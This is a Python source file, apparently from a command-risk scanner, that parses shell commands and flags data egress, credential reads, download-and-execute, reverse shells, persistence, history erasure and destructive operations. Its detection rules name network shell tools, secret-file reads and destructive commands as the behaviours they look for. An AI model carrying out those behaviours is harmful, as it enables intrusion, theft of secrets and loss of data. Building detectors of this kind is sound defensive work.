

def _host_as_written(word: str) -> str:
    word = word.strip("'\"")

    if ("://" in word):
        try:
            netloc = urllib.parse.urlsplit(word).netloc
        except ValueError:
            return ""

        # The host as written, not as `hostname` gives it: lower case hides a key from the pattern that redacts it.
        host = netloc.rsplit("@", 1)[-1]

        if (host.startswith("[")):
            return host[1:].split("]", 1)[0]

        return host.split(":", 1)[0]

    candidate = word.split("@", 1)[-1].split("/", 1)[0]

    if (candidate.startswith("[") and "]" in candidate):
        return candidate[1:candidate.index("]")]

    candidate = candidate.split(":", 1)[0]

    if (HOSTLIKE.match(candidate) and candidate.rsplit(".", 1)[-1].lower() not in FILE_EXTENSIONS):
        return candidate

    if (re.fullmatch(r"\d{1,3}(?:\.\d{1,3}){3}", candidate)):
        return candidate

    return ""


CODE_HOSTS = frozenset(["github.com", "api.github.com", "raw.githubusercontent.com"])
"""Hosts where anyone can open an account, and the account says whose a repository is and the host does not."""

ACCOUNT_NAME = r"[a-z0-9][a-z0-9_-]{0,38}"
ACCOUNT_KINDS = frozenset(["repos", "orgs", "users", "repositories"])
"""What the API puts before an account's name, or before a repository's number."""


def account_of(address: str) -> str:
    """
    Whose part of GitHub an address is, as `github.com/acme`; empty for any other address and where none is named.

    The same for the repository's page, its `git@github.com:` address and its API. A repository the API is given by
    number is that number, and a gist is `github.com/gists`. `github.com/login` is GitHub's own.
    """
    host = _host_of(address)

    if (host not in CODE_HOSTS):
        return ""

    address = address.strip("'\"")
    path = urllib.parse.urlsplit(address).path if "://" in address else re.split(r"[:/]", address, maxsplit=1)[-1]
    parts = [part for part in urllib.parse.unquote(path).lower().split("/") if part]

    if (host == "api.github.com" and parts[:1] != ["gists"]):
        parts = parts[1:] if parts and parts[0] in ACCOUNT_KINDS else []

    if (not parts or parts[0] == "login" or not re.fullmatch(ACCOUNT_NAME, parts[0])):
        return ""

    return f"github.com/{parts[0]}"


FILE_STORES = frozenset(["files", "upload", "uploads", "skills", "datasets", "libraries"])
"""
The names in an address under which the providers of models keep what is uploaded to them.

Anthropic and OpenAI have `/v1/files` and `/v1/skills`, OpenAI `/v1/uploads` as well, Google
`/upload/v1beta/files`, Mistral `/v1/files` and `/v1/libraries/<id>/documents`, Cohere `/v1/datasets` and OpenRouter
`/api/v1/files` (each provider's API reference, read 2027-01-02). A turn of a conversation (`/v1/messages`,
`/v1/responses`, `/model/<id>/invoke`) is none of them.
"""


def _path_of(address: str) -> str:
    """The path of an address, which `_host_of` has to read a host from, with its `%66` written out."""
    address = address.strip("'\"")

    if ("://" in address):
        return urllib.parse.unquote(urllib.parse.urlsplit(address).path)

    return urllib.parse.unquote("/" + address.partition("/")[2].partition("?")[0])


def _is_file_store(address: str) -> bool:
    """Whether the path of an address names a file store. `/v1/files:register` and `/v1/%66iles` do."""
    return any(part in FILE_STORES for part in re.split(r"[/:]", _path_of(address).lower()))


def reaches(address: str, gives: bool, evidence: str) -> Egress:
    """The egress to an address, which `_host_of` has to read a host from, by a request that gives it a body or that
    does not."""
    return Egress(_host_of(address),
                  gives or _data_in_address(address),
                  evidence,
                  account_of(address) if gives else "",
                  gives and _is_file_store(address),
                  address)


def _operands(command: shell.Command, value_options: frozenset) -> list:
    """The non-option words of a command, leaving out the values of the options that take one."""
    found = []
    skip = False
    ended = False

    for word in command.args:
        if (skip):
            skip = False
        elif (ended):
            found.append(word)
        elif (word == "--"):
            ended = True
        elif (word in value_options):
            skip = True
        elif (len(word) > 2 and word[0] == "-" and word[1:].isalpha() and "-" + word[-1] in value_options):
            skip = True  # `-fsSLo file`: a cluster whose last letter takes the next word
        elif (not word.startswith("-") or word == "-"):
            found.append(word)

    return found


def _data_in_address(word: str) -> bool:
    """Whether an address was built to carry data: a substitution or variable in it, or a long query value."""
    if ("$(" in word or "`" in word or re.search(r"\$\{?[A-Za-z_]", word)):
        return True

    query = urllib.parse.urlsplit(word).query if "://" in word else ""

    return any(len(value) >= 32 for values in urllib.parse.parse_qs(query).values() for value in values)


HTTPIE_BODY_ITEM = re.compile(r"^[\w.-]{1,64}(?::?=@?|@)")


def _egress_of(command: shell.Command, piped_in: bool) -> list:  # pylint: disable=too-many-branches
    program = command.program
    found = []
    redirected = any(not DEV_SOCKET.match(source) and source != "<>" for source in command.reads)

    if (program in ("http", "https", "xh")):
        # HTTPie: an optional method, the address, then request items; a body comes from items or standard input.
        operands = _operands(command,
                             frozenset(["-a", "--auth", "-o", "--output", "--proxy", "--session", "--timeout"]))
        method = operands[0].upper() if operands and operands[0].upper() in HTTP_METHODS else ""
        address = operands[1 if method else 0:][:1]
        items = operands[(2 if method else 1):]
        sends = (method in ("POST", "PUT", "PATCH") or redirected or piped_in
                 or any(HTTPIE_BODY_ITEM.match(item) for item in items))

        for word in address:
            if (_host_of(word) and not word.startswith(":")):
                found.append(reaches(word, sends, command.raw))
    elif (program in ("curl", "wget", "aria2c", "fetch")):
        options = WGET_VALUE_OPTIONS if program == "wget" else CURL_VALUE_OPTIONS
        method = " ".join(command.value("-X", "--request", "--method")).upper()
        sends = (any(command.option(name) or command.value(name) for name in SEND_OPTIONS)
                 or method in ("POST", "PUT", "PATCH", "DELETE"))

        for word in [*_operands(command, options), *command.value("--url")]:
            if (_host_of(word)):
                found.append(reaches(word, sends, command.raw))
    elif (program in ("iwr", "irm", "invoke-webrequest", "invoke-restmethod")):
        lowered = [word.lower() for word in command.args]
        sends = any(word in ("-body", "-infile") for word in lowered) or any(word in ("post", "put", "patch")
                                                                             for word in lowered)

        for word in command.args:
            if ("://" in word and _host_of(word)):
                found.append(reaches(word, sends, command.raw))
    elif (program in NETWORK_SENDERS):
        scanning = command.option("-z")

        if (program == "socat"):
            hosts = [
                match.group(1) for word in command.args
                for match in re.finditer(r"(?i)(?:tcp|udp|ssl|openssl)[46]?(?:-connect)?:([^:,\s]{1,255}):\d", word)
            ]
        else:
            hosts = [word for word in command.operands if not word.isdigit()][:1]

        for host in hosts:
            if (not scanning):
                found.append(Egress(host.lower(), True, command.raw))
    elif (program == "ssh"):
        destination = shell._ssh_operands(command)[:1]  # pylint: disable=protected-access

        for word in destination:
            found.append(Egress(word.split("@", 1)[-1].lower(), piped_in or redirected, command.raw))
    elif (program in ("scp", "sftp", "rsync")):
        operands = _operands(
            command,
            frozenset([
                "-i",
                "-P",
                "-p",
                "-o",
                "-F",
                "-J",
                "-l",
                "-e",
                "-c",
                "-S",
                "--rsh",
                "--port",
                "--exclude",
                "--include",
                "--files-from"
            ]))
        remote = [
            (index, word) for (index, word) in enumerate(operands)
            if re.match(r"^(?:[\w.-]{1,64}@)?[\w.-]{1,255}:(?!\\)", word) and not re.match(r"^[A-Za-z]:[/\\]", word)
        ]

        for (index, word) in remote:
            uploads = index == len(operands) - 1 and len(operands) > 1
            found.append(Egress(word.split("@", 1)[-1].split(":", 1)[0].lower(), uploads, command.raw))
    elif (program == "git" and command.args[:1] == ["push"]):
        place = _git_place(_git_push_target(command.args[1:]))

        if (place):
            found.append(pushed_to(place, command.raw))
    elif (program == "gh" and command.args[:2] == ["gist", "create"]):
        found.append(Egress("gist.github.com", True, command.raw))
    elif (program == "aws" and command.args[:1] == ["s3"] and command.args[1:2] in (["cp"], ["mv"], ["sync"])):
        operands = [word for word in command.args[2:] if not word.startswith("-")]

        if (len(operands) >= 2 and operands[-1].startswith("s3://") and not operands[0].startswith("s3://")):
            found.append(Egress(_bucket(operands[-1]) + ".s3.amazonaws.com", True, command.raw))
    elif (program in ("gsutil", "gcloud") and ("cp" in command.args or "rsync" in command.args)):
        operands = [word for word in command.args if not word.startswith("-")]

        if (len(operands) >= 2 and operands[-1].startswith("gs://") and not operands[-2].startswith("gs://")):
            found.append(Egress(_bucket(operands[-1]) + ".storage.googleapis.com", True, command.raw))
    elif (program == "rclone" and command.args[:1] in (["copy"], ["sync"], ["move"], ["copyto"])):
        operands = [word for word in command.args[1:] if not word.startswith("-")]

        if (len(operands) >= 2 and re.match(r"^[\w-]{2,64}:", operands[-1])):
            found.append(Egress(operands[-1].split(":", 1)[0].lower() + " (rclone remote)", True, command.raw))
    elif (program in ("dig", "nslookup", "host", "drill")):
        for word in command.operands:
            if ("$(" in word or "`" in word or "$" in word or any(len(label) >= 30 for label in word.split("."))):
                found.append(Egress(word.lower()[:255], True, command.raw))
    elif (command.code):
        for url in URL.findall(command.code)[:10]:
            if (_host_of(url)):
                found.append(reaches(url, bool(CODE_SEND.search(command.code)), command.raw))

    return [item for item in found if item.host and item.host not in LOOPBACK]


HTTP_METHODS = frozenset(["GET", "POST", "PUT", "PATCH", "DELETE", "HEAD", "OPTIONS"])


def _bucket(address: str) -> str:
    return re.sub(r"[^a-z0-9.-]", "", address.split("://", 1)[-1].split("/", 1)[0].lower())[:63] or "bucket"


def _secret_operands(words: list) -> list:
    return sorted({match.group(0)
                   for word in words
                   for match in SECRET_PATH.finditer(word)}
                  | {word
                     for word in words if SECRET_DIRECTORY.match(word)})


PATTERN_FIRST = frozenset(["grep", "egrep", "fgrep", "rg", "awk", "gawk", "sed", "jq", "yq"])
"""Readers whose first operand is a pattern, a script or a filter, and not a file."""

CODE_READ = re.compile(r"(?:\bopen|\bPath|read_text|read_bytes|readFile(?:Sync)?|\bGet-Content|\bslurp|File\.read|"
                       r"file_get_contents|\bcat)\s{0,3}\(?\s{0,3}([^)\n]{1,300})")


def _code_reads(code: str) -> list:
    """
    The arguments of the calls in inline code that read a file.

    Only what such a call is given can be a credential read. A script that opens one file and mentions `.env` in a
    string elsewhere reads the first and not the second.
    """
    return [match.group(1) for match in CODE_READ.finditer(code)][:50]


def _secrets_read(command: shell.Command) -> list:
    """What credentials one command reads: the secret files it is given to read, or the credential it prints."""
    program = command.program
    found = _secret_operands(command.reads)

    if (program in READERS):
        operands = command.operands

        if (program == "sed" and command.option("-i")):
            operands = []
        elif (program in PATTERN_FIRST and not command.option("-e", "-f", "--regexp", "--file")):
            # The first word after `grep` is what to look for, not where: `grep '\.env' notes.md` reads notes.md.
            operands = operands[1:]

        found.extend(_secret_operands(operands))
    elif (program in ("cp", "mv", "install", "rsync", "scp", "sftp")):
        found.extend(_secret_operands(command.operands[:-1]))
    elif (program in ("curl", "wget")):
        uploads = [
            value.split("=", 1)[-1].lstrip("@<")
            for value in command.value("-d", "--data", "--data-binary", "--data-raw", "-F", "--form", "--json")
            if "@" in value or "<" in value
        ]
        uploads.extend(command.value("-T", "--upload-file", "--post-file", "--body-file"))
        found.extend(_secret_operands(uploads))
    elif (program == "gh" and command.args[:2] == ["gist", "create"]):
        found.extend(_secret_operands(command.operands[2:]))
    elif (program in ("aws", "gsutil", "gcloud", "rclone", "az")
          and any(word in ("cp", "mv", "sync", "rsync", "copy", "copyto", "upload", "upload-batch")
                  for word in command.args)):
        found.extend(_secret_operands([word for word in command.args if not word.startswith("-")][:-1]))
        found.extend(_secret_operands(command.value("--file", "-f", "--source", "-s")))
    elif (program in ("http", "https", "xh")):
        found.extend(_secret_operands([word.split("@", 1)[-1] for word in command.operands if "@" in word]))
    elif (program in ("env", "printenv") and not command.operands):
        found.append("(environment)")
    elif (command.code):
        found.extend(_secret_operands(_code_reads(command.code)))

    for (name, words) in CREDENTIAL_COMMANDS:
        if (program == name and all(word in command.args for word in words)):
            found.append(f"({name} {' '.join(words)})")

    return sorted(set(found))


def _reads_program_from_stdin(command: shell.Command) -> bool:
    """Whether a command runs what arrives on its standard input, as `sh`, `bash -s` and `python -` do."""
    program = command.program

    if (program in shell.SHELLS):
        if (any(word.endswith("c") and word.startswith("-") and not word.startswith("--") for word in command.args)):
            return False

        if (command.option("-s")):
            return True  # `bash -s -- --quiet`: what follows are the script's arguments, and the script is stdin

        # `bash -eux -o pipefail`: `pipefail` is the value of `-o`, not a script to run.
        scripts = [
            word for (index, word) in enumerate(command.args)
            if not word.startswith(("-", "+")) and command.args[max(0, index - 1):index] not in (["-o"], ["+o"])
        ]

        return not scripts

    if (program in ("python", "python2", "python3")):
        return not command.option("-c", "-m") and all(word in ("-", "/dev/stdin") for word in command.operands[:1])

    if (program in ("node", "nodejs", "perl", "ruby", "php")):
        return not command.operands and not command.option("-e", "-r", "-E")

    return program in ("iex", "invoke-expression")


def _saved_as(command: shell.Command) -> list:
    """The files a download is saved to: `-o name`, the address's own last part for `curl -O` and plain `wget`."""
    program = command.program

    if (program not in ("curl", "wget")):
        return []

    addresses = [word for word in command.args if "://" in word]
    remote = [address.split("?", 1)[0].rstrip("/").rsplit("/", 1)[-1] for address in addresses]

    if (program == "curl"):
        named = command.value("-o", "--output")

        return [*named, *(remote if command.option("-O", "--remote-name", "--remote-name-all") else [])]

    named = [name for name in command.value("-O", "--output-document") if name != "-"]

    return named or ([] if command.value("-O", "--output-document") else remote)


def _targets_written(command: shell.Command) -> list:
    """Every path a command writes, replaces or deletes: redirections, and the operands that name a destination."""
    program = command.program
    found = [target for (target, _) in command.writes]
    found.extend(_saved_as(command))

    if (program == "tee"):
        found.extend(command.operands)
    elif (program in ("cp", "mv", "install", "ln") and len(command.operands) >= 2):
        found.append(command.operands[-1])
    elif (program in ("copy", "xcopy", "move")):
        # One source and one destination. Run through `cmd /c`, a quoted path with a space in it arrives as two
        # words, so everything after the source is the destination.
        named = [word for word in command.operands if not WINDOWS_SWITCH.match(word)]
        found.extend([" ".join(named[1:])] if len(named) >= 2 else [])
    elif (program in ("rm", "truncate", "shred", "unlink")):
        found.extend(command.operands)
    elif (program == "sed" and (command.option("-i") or any(word.startswith("-i") for word in command.args))):
        found.extend(command.operands[1:] if not command.option("-e", "-f") else command.operands)
    elif (program == "dd"):
        found.extend(word[3:] for word in command.args if word.startswith("of="))

    return found


KNOWN_INSTALLER_HOSTS = frozenset([
    "sh.rustup.rs",
    "get.docker.com",
    "astral.sh",
    "bun.sh",
    "deno.land",
    "get.pnpm.io",
    "fnm.vercel.app",
    "starship.rs",
    "get.helm.sh",
    "install.python-poetry.org",
    "sdk.cloud.google.com",
    "get.sdkman.io",
    "mise.run",
    "get.volta.sh",
    "install.determinate.systems",
    "ohmyposh.dev",
    "pyenv.run",
    "get.k3s.io",
    "cli.github.com"
])
"""Hosts whose documented installation is a script piped to a shell. Running one is still running fetched code, so
it is reported, at low: it is what a developer asked for far more often than what an attacker planted."""

INSTALLER_PATHS = {
    "deno.land": re.compile(r"/(?:x/install(?:@[\w.-]{1,64})?/)?install\.(?:sh|ps1)"),
    "fnm.vercel.app": re.compile(r"/install"),
}
"""
The installer itself, on the hosts of `KNOWN_INSTALLER_HOSTS` where the host does not say whose a script is.

`deno.land/x/<name>` serves what anyone published there while it took modules. `install` is Deno's own module, which
`deno.land/install.sh` redirects to (seen 2027-01-02). `fnm.vercel.app` is one name on a host that gives names out, so
what it serves is fnm's for as long as fnm keeps it; its README documents `/install` and nothing else.
"""

PROFILE_ROUTINE = re.compile(
    r"^\s{0,8}(?:#[^\n]{0,200}|(?:export\s{1,4})?PATH=[\"']?(?:\$HOME|~|\$\{HOME\}|/usr/local|/opt/homebrew|\$PATH)"
    r"[\w/.:${}\"'-]{0,200}|alias\s{1,4}[\w-]{1,32}=[^\n;|&`$]{1,120}|"
    r"export\s{1,4}(?:EDITOR|VISUAL|PAGER|LANG|LC_ALL|NVM_DIR|PYENV_ROOT|GOPATH|JAVA_HOME|BUN_INSTALL|PNPM_HOME)="
    r"[\w/.:${}\"' -]{0,160}|(?:source|\.)\s{1,4}[\"']?(?:\$HOME|~)/\.(?:cargo/env|nvm/nvm\.sh|fzf\.(?:bash|zsh)|"
    r"asdf/asdf\.sh)[\"']?|eval\s{1,4}\"\$\((?:[\w/.-]{0,64}/)?(?:pyenv|rbenv|nodenv|direnv|starship|zoxide|fnm|mise|"
    r"brew|conda)\s[\w -]{1,40}\)\")\s{0,8}$")
"""Lines an installer or a developer ordinarily adds to a shell profile: a `PATH` entry under the home directory, an
alias with nothing run inside it, a well-known tool's own initializer. A profile write of only these is a change,
not persistence; `PATH` put ahead of the system's from a temporary directory is not among them."""


def _is_decoder(command: shell.Command) -> bool:
    program = command.program

    if (program in ("base64", "base32")):
        return command.option("-d", "-D", "--decode")

    if (program == "xxd"):
        return command.option("-r")

    if (program == "openssl"):
        return command.option("-d") or "-d" in command.args

    return program == "uudecode"


def _is_known_installer(item: Egress) -> bool:
    path = INSTALLER_PATHS.get(item.host)

    return item.host in KNOWN_INSTALLER_HOSTS and (path is None or path.fullmatch(_path_of(item.address)) is not None)


def _risky(commands: tuple) -> list:  # pylint: disable=too-many-branches,too-many-statements
    found = []

    def add(name: str, technique: str, command: shell.Command):
        if (not any(item[0] == name and item[2] == command.raw for item in found)):
            found.append((name, technique, command.raw))

    downloaded = {}
    assigned = {}

    for command in commands:
        program = command.program
        line = shell.pipeline_of(commands, command)
        upstream = line[:command.position] if command.position < len(line) else []

        # Download and run, decode and run: a pipe from the source to something that runs its input.
        if (_reads_program_from_stdin(command) and upstream):
            between = upstream[1:]

            if (all(other.program in PASS_THROUGH or _is_decoder(other) or other.program in FETCHERS
                    for other in between)):
                fetched = [item for other in upstream if other.program in FETCHERS for item in _egress_of(other, False)]

                if (fetched and all(map(_is_known_installer, fetched))):
                    add("known_installer_run", "T1105", command if len(command.raw) > 8 else upstream[0])
                elif (any(other.program in FETCHERS for other in upstream)):
                    add("download_and_execute", "T1105", command if len(command.raw) > 8 else upstream[0])

                if (any(_is_decoder(other) for other in upstream)):
                    add("decode_and_execute", "T1027", command)

        # ... or a substitution that is the whole program: `sh -c "$(curl ...)"`, `bash <(curl ...)`, `eval "$(...)"`.
        if (command.via in ("-c$(", "eval$(") or
            (command.via == "<(" and command.parent >= 0 and commands[command.parent].program in STDIN_PROGRAMS)):
            if (program in FETCHERS):
                add("download_and_execute", "T1105", commands[command.parent])
            elif (_is_decoder(command)):
                add("decode_and_execute", "T1027", commands[command.parent])

        # ... or a file fetched and then run in the same line.
        if (program in ("curl", "wget")):
            # Saved under a name, under the address's own, or by redirection: `curl -s url > p.sh; sh p.sh`.
            for name in [*_saved_as(command), *(target for (target, _) in command.writes)]:
                downloaded[name.removeprefix("./")] = command
        elif (downloaded and command.argv):
            invoked = command.argv[len(command.argv) - len(command.args) - len(command.globals) - 1].removeprefix("./")
            script = next((word.removeprefix("./") for word in command.operands[:1]), "")

            if (invoked in downloaded or (program in STDIN_PROGRAMS and script in downloaded)):
                add("download_and_execute", "T1105", command)

        if (command.code):
            if (CODE_FETCH.search(command.code) and CODE_EXEC.search(command.code)):
                add("download_and_execute", "T1105", command)

            if (CODE_DECODE.search(command.code) and CODE_EXEC.search(command.code)):
                add("decode_and_execute", "T1027", command)

            connects = re.search(r"(?i)\.connect(?:_ex)?\(|fsockopen\(|TCPSocket|TCPClient", command.code) is not None

            # A socket and a subprocess in one script is a port check as often as a shell; the connection is not.
            if (connects and CODE_SOCKET_SHELL.search(command.code)):
                add("reverse_shell", "T1059", command)

        if (program in ("pwsh", "powershell")
                and any(word.lower() in ("-enc", "-encodedcommand", "-e", "-ec") for word in command.args[:-1])):
            add("decode_and_execute", "T1027", command)

        if (program == "certutil" and any("urlcache" in word.lower() for word in command.args)
                or program == "bitsadmin" and any(word.lower() == "/transfer" for word in command.args)
                or program in ("mshta", "regsvr32") and any("http" in word.lower() for word in command.args)):
            add("download_and_execute", "T1105", command)

        # A reverse shell: a shell bound to a socket, by redirection or by a tool made for it.
        sockets = [DEV_SOCKET.match(target) for (target, _) in command.writes]
        remote = [match for match in sockets if match and match.group(1).lower() not in LOOPBACK]

        if (remote and (program in shell.SHELLS or program in ("exec", "") or "<>" in command.reads)):
            add("reverse_shell", "T1059.004", command)

        if (program in ("nc", "ncat", "netcat") and (command.option("-e", "-c", "--exec", "--sh-exec"))):
            add("reverse_shell", "T1059.004", command)

        if (program == "socat" and any(re.search(r"(?i)\b(?:exec|system):", word) for word in command.args)):
            add("reverse_shell", "T1059.004", command)

        if (program in shell.SHELLS and command.option("-i")
                and any(other.program in ("nc", "ncat", "netcat", "telnet") for other in line)):
            add("reverse_shell", "T1059.004", command)

        # A variable the line set earlier and writes through later: `d="$HOME/.config/autostart"` and then
        # `cat > "$d/x.desktop"`.
        if (not program):
            assigned.update(command.assignments)

        # Persistence: a write to where the system or the shell will run it again.
        for target in _targets_written(command):
            if (program in ("rm", "shred", "unlink", "truncate")):
                continue

            target = SHELL_VARIABLE.sub(lambda found: assigned.get(found.group(1) or found.group(2), found.group(0)),
                                        target)

            name = target.replace("\\", "/").rsplit("/", 1)[-1]

            if (name in PROFILE_FILES):
                written = " ".join(command.operands) if program in ("echo", "printf") else command.heredoc
                routine = bool(written) and all(
                    PROFILE_ROUTINE.match(line) for line in written.splitlines() if line.strip())
                add("shell_profile_change" if routine else "shell_profile_persistence", "T1546.004", command)

            written = " ".join(command.operands) if program in ("echo", "printf") else command.heredoc

            for (kind, technique) in written_persistence(target, written):
                add(kind, technique, command)

        if (program == "crontab" and not command.option("-l", "-r") and (command.operands or command.position > 0)):
            add("scheduled_persistence", "T1053.003", command)

        # A job handed to `at` on its input, which is how a command line schedules one without a terminal.
        if (program == "at" and command.position > 0 and not command.option("-l", "-r", "-d", "-c")):
            add("scheduled_persistence", "T1053.002", command)

        if (program == "launchctl" and command.args[:1] in (["load"], ["bootstrap"])
                or program == "schtasks" and any(word.lower() == "/create" for word in command.args)):
            add("scheduled_persistence", "T1053", command)

        if (program == "reg" and command.args[:1] and command.args[0].lower() == "add"
                and any(RUN_KEY.search(word) for word in command.args)):
            add("registry_run_key_persistence", "T1547.001", command)

        if (program == "reg" and command.args[:1] and command.args[0].lower() == "add"):
            lowered = [word.lower() for word in command.args]
            value = next((lowered[index + 1] for (index, word) in enumerate(lowered[:-1]) if word == "/v"), "")

            for (key, name, technique) in REGISTRY_AUTOSTART:
                if (name in (None, value) and any(key.search(word) for word in command.args[1:])):
                    add("registry_autostart_persistence", technique, command)

            if (value == "sd" and any(TASK_TREE_KEY.search(word) for word in command.args[1:])):
                add("scheduled_task_hidden", "T1564", command)

        if (program == "bitsadmin" and any(word.lower() == "/setnotifycmdline" for word in command.args)):
            add("bits_job_persistence", "T1197", command)

        if (program == "sc" and any(word.lower() == "create" for word in command.args[:2])
                and any(word.lower().startswith("binpath=") for word in command.args)):
            add("service_persistence", "T1543.003", command)

        if (program in ("pwsh", "powershell", "wmic")):
            text = " ".join(command.args)

            if (WMI_CONSUMER.search(text) and WMI_CREATE.search(text)):
                add("wmi_subscription_persistence", "T1546.003", command)

        if (program in ("pwsh", "powershell") and command.code):
            for (kind, technique) in _powershell_persistence(command.code):
                add(kind, technique, command)

            # A line of the script that runs sc, schtasks, reg or bitsadmin is read as that command.
            for line in PS_NATIVE.findall(command.code)[:64]:
                for (kind, technique, _) in _risky(shell.parse(line)):
                    add(kind, technique, command)

        if (program == "systemctl" and "enable" in command.operands):
            add("service_enable", "T1543.002", command)

        # Erasing the shell's history.
        history_files = [target for target in _targets_written(command) if target.endswith("_history")]

        if (program == "unset" and "HISTFILE" in command.args or command.assignments.get("HISTFILE") == "/dev/null"
                or command.assignments.get("HISTSIZE") == "0"
                or program == "export" and any(word in ("HISTFILE=/dev/null", "HISTSIZE=0") for word in command.args)
                or program == "set" and command.args[:2] == ["+o", "history"]
                or program == "history" and command.option("-c") or history_files):
            add("history_tampering", "T1070.003", command)

    return found


def _scoped(default: str, words) -> str:
    """`default`, raised to high where the command names production and lowered to low where it names scratch."""
    text = " ".join(words)

    if (PRODUCTION_SCOPE.search(text)):
        return "high"

    return "low" if SCRATCH_SCOPE.search(text) else default


def _in_order(words: list, sequence: tuple) -> bool:
    """Whether `sequence` is found in order among `words`, as `compute instances delete` is in a gcloud line."""
    position = 0

    for word in words:
        if (word == sequence[position]):
            position += 1

            if (position == len(sequence)):
                return True

    return False


def _discarded_work(commands: tuple) -> list:
    """
    The two git commands of one line that together throw away every change not committed, as `_destructive` has them.

    `git reset --hard` drops the changes to files git tracks, and `git clean -f` deletes the files it does not.
    Either alone is everyday work. Together nothing is left to recover from, unless the line stashed it first.
    """
    dropped = []
    deleted = []
    scope = []

    for command in commands:
        (verb, words) = ("".join(command.args[:1]), command.args[1:])

        if (command.program == "cd"):
            scope.extend(command.operands)

        if (command.program != "git"):
            continue

        operands = _git_operands(words, frozenset({"-e", "--exclude", "-s", "--source"}))

        if (verb == "stash" and words[:1] not in (["pop"], ["apply"], ["drop"], ["clear"], ["list"], ["show"])):
            return []

        if (verb == "reset" and "--hard" in words
                or verb in ("checkout", "restore") and operands[-1:] in (["."], [":/"], ["*"])
                and not ("--staged" in words and "--worktree" not in words)):
            dropped.append(command)
        elif (verb == "clean" and command.option("-f", "--force") and not _is_dry_run(words)
              and all(word in (".", ":/", "*") for word in operands)):
            deleted.append(command)

    both = {tuple(command.globals) for command in dropped} & {tuple(command.globals) for command in deleted}

    found = {"medium": [], "low": []}

    for checkout in sorted(both):
        scratch = SCRATCH_SCOPE.search(" ".join([*scope, *checkout]))
        found["low" if scratch else "medium"].append(checkout)

    # A line that does it to several checkouts is one finding, for one that is not a scratch directory if any is.
    for (severity, checkouts) in found.items():
        if (checkouts):
            pair = [
                next(command for command in done if tuple(command.globals) == checkouts[0])
                for done in (dropped, deleted)
            ]

            return [("discard_uncommitted_work", severity, command.raw) for command in pair]

    return []


def _destructive(commands: tuple) -> list:  # pylint: disable=too-many-branches,too-many-statements,too-many-locals
    found = _discarded_work(commands)

    def add(name: str, severity: str, command: shell.Command):
        if (not any(item[0] == name and item[2] == command.raw for item in found)):
            found.append((name, severity, command.raw))

    for command in commands:
        program = command.program
        args = command.args
        lowered = [word.lower() for word in args]
        plain = [word for word in args if not word.startswith("-")]
        scope = [*args, *command.globals]

        # A rehearsal destroys nothing.
        if (any(word.startswith("--dry-run") or word in ("--dryrun", "--what-if", "-WhatIf") for word in args)):
            continue

        if (program == "rm" and (command.option("-r", "-R", "--recursive") or "--no-preserve-root" in args)):
            if ("--no-preserve-root" in args or any(ROOTISH.match(word) for word in command.operands)):
                add("recursive_delete", "high", command)
        elif (program == "find" and command.operands and ROOTISH.match(command.operands[0])
              and ("-delete" in args or ("-exec" in args and "rm" in args))
              and not any(word in FIND_FILTERS for word in args)):
            # `find . -name '*.pyc' -delete` removes what it names; with no test at all it removes everything.
            add("recursive_delete", "high", command)
        elif (program in ("rd", "rmdir") and "/s" in lowered or program in ("del", "erase") and "/s" in lowered
              or program in ("remove-item", "ri", "rm") and "-recurse" in lowered):
            if (any(ROOTISH.match(word.strip("'\"")) for word in args)):
                add("recursive_delete", "high", command)
        elif (program == "git" and args[:1] == ["push"]):
            forced = any(
                word in ("--force", "-f",
                         "--mirror") or (word.startswith("-") and not word.startswith("--") and "f" in word[1:])
                for word in args[1:])
            refs = [word for word in args[1:] if not word.startswith("-")][1:]
            plus = [word for word in refs if word.startswith("+")]
            deleting = "--delete" in args or "-d" in args
            deleted = refs if deleting else [word[1:] for word in refs if word.startswith(":") and len(word) > 1]

            if (forced or plus):
                protected = (not refs or "--all" in args or "--mirror" in args
                             or any(PROTECTED_BRANCH.search(word) for word in refs))
                add("force_push", "high" if protected else "medium", command)

            if (deleted):
                add("remote_branch_delete",
                    "high" if any(PROTECTED_BRANCH.search(word) for word in deleted) else "medium",
                    command)
        elif (program in ("terraform", "tofu", "terragrunt")):
            verb = plain[0] if plain else ""

            # `plan -destroy` shows what a destroy would do and changes nothing.
            if (verb == "destroy" or (verb == "apply" and "-destroy" in args)):
                add("infrastructure_destroy", _scoped("high", scope), command)
        elif (program == "pulumi" and plain[:1] == ["destroy"] or program == "gh" and plain[:2] == ["repo", "delete"]
              or program == "aws" and _in_order(plain, ("cloudformation", "delete-stack"))
              or program == "gcloud" and _in_order(plain, ("projects", "delete"))
              or program == "az" and _in_order(plain,
                                               ("group", "delete")) or program == "cdk" and plain[:1] == ["destroy"]):
            add("infrastructure_destroy", _scoped("high", scope), command)
        elif (program == "aws" and plain[:1] == ["s3"] and (plain[1:2] == ["rb"] or
                                                            (plain[1:2] == ["rm"] and "--recursive" in args))
              or program == "gsutil" and "rm" in args and any(word in ("-r", "-R", "-rf") for word in args)
              or program == "gcloud" and plain[:2] == ["storage", "rm"] and any(word in ("-r", "--recursive")
                                                                                for word in args)
              or program == "az" and plain[:1] == ["storage"] and any(word.startswith("delete") for word in plain)):
            add("cloud_storage_delete", _scoped("high", scope), command)
        elif (program in CLOUD_DELETES and any(_in_order(plain, sequence) for sequence in CLOUD_DELETES[program])):
            add("cloud_resource_delete", _scoped("high", scope), command)
        elif (program in ("kubectl", "oc")):
            operands = _operands(command, KUBECTL_VALUE_OPTIONS)

            if (operands[:1] == ["delete"]):
                kinds = {kind.split("/", 1)[0].lower() for kind in operands[1:2] for kind in kind.split(",")}
                everything = "--all" in args or "--all-namespaces" in args or "-A" in args

                if (kinds & KUBECTL_BROAD_KINDS or everything):
                    add("cluster_delete", _scoped("high", scope), command)
                elif (kinds & KUBECTL_WORKLOAD_KINDS):
                    add("cluster_delete", _scoped("medium", scope), command)
        elif (program == "helm" and plain[:1] in (["uninstall"], ["delete"])):
            add("cluster_delete", _scoped("medium", scope), command)
        elif (program == "dd" and any(re.match(r"of=/dev/(?:sd|nvme|hd|vd|disk|mmcblk)", word) for word in args)
              or program.startswith("mkfs") and any(word.startswith("/dev/") for word in command.operands)
              or program in ("chmod", "chown") and command.option("-R")
              and any(ROOTISH.match(word) and word not in (".", "./", "*") for word in command.operands)):
            add("disk_destruction", "high", command)
        elif (program == "dropdb"):
            add("drop_database_object", _scoped("high", scope), command)
        elif (program in ("redis-cli", "valkey-cli") and any(word.upper() in ("FLUSHALL", "FLUSHDB") for word in args)):
            add("data_store_flush", _scoped("high", scope), command)

        if (program in DATABASE_CLIENTS):
            fed = command.heredoc or command.herestring
            line = shell.pipeline_of(commands, command)
